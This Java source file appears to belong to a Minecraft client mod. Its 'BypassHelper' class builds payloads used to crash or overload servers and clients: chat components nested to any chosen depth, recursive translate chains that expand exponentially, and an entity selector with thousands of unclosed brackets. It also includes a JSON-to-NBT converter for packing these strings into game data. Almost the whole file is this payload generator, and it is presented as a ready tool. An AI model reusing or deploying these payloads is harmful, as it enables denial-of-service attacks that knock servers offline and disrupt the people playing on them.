package us.whitedev.helpers;

import com.google.gson.JsonElement;
import com.google.gson.JsonParser;
import net.minecraft.nbt.NbtCompound;
import net.minecraft.nbt.NbtElement;
import net.minecraft.nbt.NbtList;
import net.minecraft.nbt.NbtString;

import java.util.Collections;
import java.util.Locale;

public class BypassHelper {

    public String generateString(int levels, StringType type) {
        return generateString(levels, type.toString());
    }

    public String generateString(int levels, String typeString) {
        StringType type = BypassHelper.StringType.valueOf(typeString.toUpperCase(Locale.ROOT));
        switch (type) {
            case BOOST1 -> {
                return "{" +
                        "extra:[{".repeat(levels) +
                        "text:م}],".repeat(levels) +
                        "text:م}";
            }
            case BOOST2 -> {
                return "{" +
                        "\"extra\":[{".repeat(levels) +
                        "\"text\":\"م\"}],".repeat(levels) +
                        "\"text\":\"م\"}";
            }
            case MODERN1 -> {
                String pageContent = "{translate:chat.type.text,with:[{text:م}]}";
                for (int i = 0; i < levels; i++)
                    pageContent = pageContent.replace("text:م", "translate:chat.type.text,with:[{text:م}]");
                return pageContent;
            }
            case MODERN2 -> {
                String pageContent = "{\"translate\":\"chat.type.text\",\"with\":[{\"text\":\"م\"}]}";
                for (int i = 0; i < levels; i++)
                    pageContent = pageContent.replace("\"text\":\"م\"", "\"translate\":\"chat.type.text\",\"with\":[{\"text\":\"م\"}]");
                return pageContent;
            }
            case HARD -> {
                String inner = "\"..\"";
                for (int i = 0; i < levels; i++)
                    inner = String.format("{\"translate\":\"%%1$s\",\"with\":[%s]}", inner);
                return inner;
            }
            default -> {
                return ".".repeat(levels);
            }
        }
    }

    public String getNBTTagString(int chars) {
        return " @e[nbt={\"a\":" + String.join("", Collections.nCopies(chars, "[")) + "}]";
    }

    public NbtElement convertJsonToNBT(JsonElement json) {
        if (json.isJsonPrimitive()) {
            return NbtString.of(json.getAsString());
        } else if (json.isJsonObject()) {
            NbtCompound tag = new NbtCompound();
            for (var entry : json.getAsJsonObject().entrySet()) {
                tag.put(entry.getKey(), convertJsonToNBT(entry.getValue()));
            }
            return tag;
        } else if (json.isJsonArray()) {
            NbtList list = new NbtList();
            for (JsonElement element : json.getAsJsonArray()) {
                list.add(convertJsonToNBT(element));
            }
            return list;
        }
        return NbtString.of("");
    }

    public NbtCompound convert(String jsonString) {
        JsonElement json = JsonParser.parseString(jsonString);
        NbtElement tag = convertJsonToNBT(json);
        if (tag instanceof NbtCompound compound) {
            return compound;
        } else {
            NbtCompound fallback = new NbtCompound();
            fallback.put("text", tag);
            return fallback;
        }
    }

    public enum StringType {
        BOOST1, BOOST2, MODERN1, MODERN2, HARD, DEFAULT
    }
}
